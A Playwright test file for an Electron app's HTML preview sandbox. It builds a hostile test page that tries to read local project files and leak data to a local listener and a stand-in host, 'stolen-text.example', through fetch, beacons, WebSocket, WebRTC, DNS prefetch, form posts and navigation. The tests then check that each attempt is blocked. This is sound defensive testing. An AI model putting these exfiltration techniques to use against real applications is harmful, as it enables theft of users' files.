import { test, expect, type ElectronApplication, type Page } from '@playwright/test';
import { createSocket, type Socket } from 'node:dgram';
import { mkdir, readFile, writeFile } from 'node:fs/promises';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { networkInterfaces } from 'node:os';
import { join } from 'node:path';
import { bootApp, sendMenu, type BootedApp } from './fixtures/electron-app';

/**
 * An untrusted `.html` file opened in the preview must not read conception
 * files or send anything out: not over HTTP, not over WebRTC, not as a DNS
 * lookup, and not through the system browser without the user's agreement.
 */

// 1×1 transparent PNG.
const PNG_1x1 = Buffer.from(
  'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==',
  'base64',
);

const SECRET_NAME = 'stolen-text.example';

/** A local "attacker" that records whatever reaches it over HTTP, TCP or UDP. */
interface Listener {
  received: string[];
  http: string;
  /** Non-loopback address when the host has one: WebRTC does not try loopback. */
  host: string;
  port: number;
  udpPort: number;
  close(): void;
}

async function startListener(): Promise<Listener> {
  const received: string[] = [];
  const server: Server = createServer((request, response) => {
    received.push(`http ${request.url}`);
    response.setHeader('access-control-allow-origin', '*');
    response.end('ok');
  });
  // Also counts WebSocket and TURN-over-TCP attempts, which are not requests.
  server.on('connection', () => received.push('tcp connection'));
  await new Promise<void>((done) => server.listen(0, '0.0.0.0', done));
  const udp: Socket = createSocket('udp4');
  udp.on('message', () => received.push('udp packet'));
  await new Promise<void>((done) => udp.bind(0, '0.0.0.0', done));
  const port = (server.address() as AddressInfo).port;
  const externalInterface = Object.values(networkInterfaces())
    .flatMap((addresses) => addresses ?? [])
    .find((address) => address.family === 'IPv4' && !address.internal);
  return {
    received,
    http: `http://127.0.0.1:${port}`,
    host: externalInterface?.address ?? '127.0.0.1',
    port,
    udpPort: udp.address().port,
    close: () => {
      server.closeAllConnections();
      server.close();
      udp.close();
    },
  };
}

function hostilePage(listener: Listener): string {
  return `<!doctype html>
<iframe id="secret-frame" src="../knowledge/index.md"></iframe>
<iframe src="${listener.http}/iframe"></iframe>
<form id="form" method="post" action="${listener.http}/form"><input name="a" value="b"></form>
<pre id="out"></pre>
<script>
const attempts = {};
const note = (name, value) => {
  attempts[name] = value;
  document.getElementById('out').textContent = JSON.stringify(attempts);
};
const attempt = (name, run) => {
  try { run(); note(name, 'tried'); } catch (error) { note(name, 'threw'); }
};
const addLink = (rel, href) => {
  const link = document.createElement('link');
  link.rel = rel;
  link.href = href;
  document.head.append(link);
};
fetch('../knowledge/index.md').then((r) => r.text()).then((t) => note('read', t), () => note('read', 'blocked'));
const reader = new XMLHttpRequest();
reader.onload = () => note('xhrRead', reader.responseText);
reader.onerror = () => note('xhrRead', 'blocked');
attempt('xhr', () => { reader.open('GET', '../knowledge/index.md'); reader.send(); });
fetch('${listener.http}/fetch').then(() => note('fetch', 'sent'), () => note('fetch', 'blocked'));
attempt('image', () => { new Image().src = '${listener.http}/image'; });
attempt('script', () => {
  const script = document.createElement('script');
  script.src = '${listener.http}/script';
  document.head.append(script);
});
attempt('style', () => addLink('stylesheet', '${listener.http}/style'));
attempt('beacon', () => navigator.sendBeacon('${listener.http}/beacon'));
attempt('socket', () => new WebSocket('ws://127.0.0.1:${listener.port}/socket'));
attempt('prefetch', () => addLink('prefetch', '${listener.http}/prefetch'));
attempt('modulepreload', () => addLink('modulepreload', '${listener.http}/modulepreload'));
attempt('preconnect', () => addLink('preconnect', '${listener.http}/'));
attempt('dnsPrefetch', () => addLink('dns-prefetch', 'http://${SECRET_NAME}/'));
attempt('worker', () => new Worker('${listener.http}/worker'));
attempt('webrtc', () => {
  const login = { username: 'u', credential: 'p' };
  const peer = new RTCPeerConnection({ iceServers: [
    { urls: 'stun:${listener.host}:${listener.udpPort}' },
    { urls: 'stun:${SECRET_NAME}:3478' },
    { urls: 'turn:${listener.host}:${listener.udpPort}?transport=udp', ...login },
    { urls: 'turn:${listener.host}:${listener.port}?transport=tcp', ...login },
    { urls: 'turn:localhost:${listener.port}?transport=tcp', ...login },
    { urls: 'turn:${SECRET_NAME}:3478?transport=tcp', ...login },
  ] });
  peer.createDataChannel('leak');
  peer.createOffer().then((offer) => peer.setLocalDescription(offer))
    .then(() => note('webrtcOffer', 'made'), () => note('webrtcOffer', 'failed'));
});
attempt('form', () => document.getElementById('form').submit());
setTimeout(() => {
  try {
    const frameText = document.getElementById('secret-frame').contentDocument?.body?.textContent;
    note('frameRead', frameText || 'blocked');
  } catch (error) { note('frameRead', 'blocked'); }
}, 1000);
setTimeout(() => attempt('popup', () => window.open('${listener.http}/popup')), 1200);
setTimeout(() => attempt('address', () => { location.href = '${listener.http}/address?stolen'; }), 1400);
setTimeout(() => attempt('addressAgain', () => { location.href = '${listener.http}/again'; }), 2000);
setTimeout(() => note('finished', true), 3500);
</script>`;
}

interface Question {
  detail: string;
  buttons: string[];
  defaultId: number;
  cancelId: number;
}

/** Replace the native question and the system browser with recorders. */
async function recordQuestions(app: ElectronApplication): Promise<void> {
  await app.evaluate(({ dialog, shell }) => {
    const state = { questions: [] as unknown[], answers: [] as unknown[], opened: [] as string[] };
    (globalThis as any).__guard = state;
    dialog.showMessageBox = ((_window: unknown, question: unknown) => {
      state.questions.push(question);
      return new Promise((answer) => state.answers.push(answer));
    }) as any;
    shell.openExternal = async (address) => {
      state.opened.push(address);
    };
  });
}

const askedQuestions = (app: ElectronApplication): Promise<Question[]> =>
  app.evaluate(() => (globalThis as any).__guard.questions);

const openedAddresses = (app: ElectronApplication): Promise<string[]> =>
  app.evaluate(() => (globalThis as any).__guard.opened);

const answerQuestion = (app: ElectronApplication, button: number): Promise<void> =>
  app.evaluate((_electron, response) => {
    (globalThis as any).__guard.answers.shift()({ response, checkboxChecked: false });
  }, button);

/** Run an expression inside the previewed page. */
function inPreview<Result>(app: ElectronApplication, expression: string): Promise<Result> {
  return app.evaluate(({ webContents }, code) => {
    const preview = webContents.getAllWebContents().find((c) => c.getType() === 'webview');
    return preview ? preview.executeJavaScript(code, true) : null;
  }, expression);
}

async function openPreview(window: Page, app: ElectronApplication, name: string): Promise<void> {
  await sendMenu(app, 'show-resources');
  await window
    .locator('.resources-card', { hasText: name })
    .locator('.resources-card-body')
    .click();
  await expect(window.locator('.html-modal .html-webview')).toBeVisible();
}

async function bootWithResources(files: Record<string, string | Buffer>): Promise<BootedApp> {
  const booted = await bootApp({
    prepare: async (conceptionDir) => {
      const resources = join(conceptionDir, 'resources');
      await mkdir(resources, { recursive: true });
      for (const [name, content] of Object.entries(files)) {
        await writeFile(join(resources, name), content);
      }
    },
  });
  await recordQuestions(booted.app);
  return booted;
}

test('a hostile page reads no file and sends nothing out', async () => {
  const listener = await startListener();
  const booted = await bootWithResources({ 'hostile.html': hostilePage(listener) });
  const { app, window, userDataDir } = booted;
  try {
    const netLog = join(userDataDir, 'net-log.json');
    await app.evaluate(
      ({ session }, path) => session.defaultSession.netLog.startLogging(path),
      netLog,
    );
    await openPreview(window, app, 'hostile.html');

    const readAttempts = async (): Promise<Record<string, unknown>> =>
      JSON.parse(
        (await inPreview<string>(app, "document.getElementById('out')?.textContent || '{}'")) ??
          '{}',
      );
    await expect.poll(async () => (await readAttempts()).finished, { timeout: 15_000 }).toBe(true);

    expect(await readAttempts()).toMatchObject({
      read: 'blocked',
      xhrRead: 'blocked',
      frameRead: 'blocked',
      fetch: 'blocked',
      webrtcOffer: 'made',
      dnsPrefetch: 'tried',
      popup: 'tried',
      address: 'tried',
      addressAgain: 'tried',
    });
    expect(listener.received).toEqual([]);

    // A host name lookup can carry stolen text too.
    await app.evaluate(({ session }) => session.defaultSession.netLog.stopLogging());
    const networkLog = await readFile(netLog, 'utf8');
    expect(networkLog.includes('"constants"')).toBe(true);
    expect(networkLog.includes(SECRET_NAME)).toBe(false);

    // The address change became one question; the second one was dropped.
    const questions = await askedQuestions(app);
    expect(questions).toHaveLength(1);
    expect(questions[0].detail).toContain(`${listener.http}/address?stolen`);
    expect(questions[0].defaultId).toBe(questions[0].cancelId);
    expect(questions[0].buttons[questions[0].cancelId]).toBe('Cancel');
    await answerQuestion(app, questions[0].cancelId);
    expect(await openedAddresses(app)).toEqual([]);
  } finally {
    await booted.cleanup();
    listener.close();
  }
});

test('a page that redirects itself asks first and requests nothing', async () => {
  const listener = await startListener();
  const booted = await bootWithResources({
    'redirect.html': `<!doctype html><meta http-equiv="refresh" content="0;url=${listener.http}/refresh"><p>x</p>`,
  });
  const { app, window } = booted;
  try {
    await openPreview(window, app, 'redirect.html');
    await expect.poll(async () => (await askedQuestions(app)).length).toBe(1);
    expect(listener.received).toEqual([]);
    expect(await openedAddresses(app)).toEqual([]);
  } finally {
    await booted.cleanup();
    listener.close();
  }
});

test('an ordinary page renders with its local assets, and its links ask', async () => {
  const booted = await bootWithResources({
    'report.css': '#styled { color: rgb(1, 2, 3); }',
    'pixel.png': PNG_1x1,
    'chart.js': "document.getElementById('external').textContent = 'drawn';",
    'report.html': `<!doctype html><link rel="stylesheet" href="report.css">
<p id="styled">styled</p><img id="image" src="pixel.png">
<p id="inline"></p><p id="external"></p>
<a id="link" href="https://example.com/page?a=1&b=2">link</a>
<a id="mail" href="mailto:someone@example.com">mail</a>
<script>document.getElementById('inline').textContent = 'ran';</script>
<script src="chart.js"></script>`,
  });
  const { app, window } = booted;
  try {
    await openPreview(window, app, 'report.html');
    await expect
      .poll(() =>
        inPreview(
          app,
          `({
            color: getComputedStyle(document.getElementById('styled')).color,
            imageWidth: document.getElementById('image').naturalWidth,
            inline: document.getElementById('inline').textContent,
            external: document.getElementById('external').textContent,
          })`,
        ),
      )
      .toEqual({ color: 'rgb(1, 2, 3)', imageWidth: 1, inline: 'ran', external: 'drawn' });

    const openButton = 1;
    await inPreview(app, "document.getElementById('link').click()");
    await expect.poll(async () => (await askedQuestions(app)).length).toBe(1);
    expect(await openedAddresses(app)).toEqual([]);
    await answerQuestion(app, openButton);
    await expect.poll(() => openedAddresses(app)).toEqual(['https://example.com/page?a=1&b=2']);

    // The answered question no longer blocks the next one.
    await inPreview(app, "document.getElementById('mail').click()");
    await expect.poll(async () => (await askedQuestions(app)).length).toBe(2);
    expect((await askedQuestions(app))[1].detail).toContain('mailto:someone@example.com');
    await answerQuestion(app, openButton);
    await expect.poll(async () => (await openedAddresses(app)).length).toBe(2);
  } finally {
    await booted.cleanup();
  }
});

test('every condash-file answer carries the content policy and keeps its type', async () => {
  const booted = await bootWithResources({
    'drawing.svg': '<svg xmlns="http://www.w3.org/2000/svg"/>',
    'pixel.png': PNG_1x1,
  });
  const { app, conceptionDir } = booted;
  try {
    const answerFor = (path: string) =>
      app.evaluate(
        async ({ net }, url) => {
          const response = await net.fetch(url);
          return {
            status: response.status,
            type: response.headers.get('content-type'),
            policy: response.headers.get('content-security-policy') ?? '',
          };
        },
        `condash-file:///${path.split('/').filter(Boolean).map(encodeURIComponent).join('/')}`,
      );

    const drawing = await answerFor(join(conceptionDir, 'resources', 'drawing.svg'));
    expect(drawing).toMatchObject({ status: 200, type: 'image/svg+xml' });
    const picture = await answerFor(join(conceptionDir, 'resources', 'pixel.png'));
    expect(picture).toMatchObject({ status: 200, type: 'image/png' });
    const outside = await answerFor('/etc/hostname');
    expect(outside.status).toBe(403);
    for (const answer of [drawing, picture, outside]) {
      expect(answer.policy).toContain('sandbox allow-scripts');
      expect(answer.policy).toContain("default-src 'none'");
    }
  } finally {
    await booted.cleanup();
  }
});
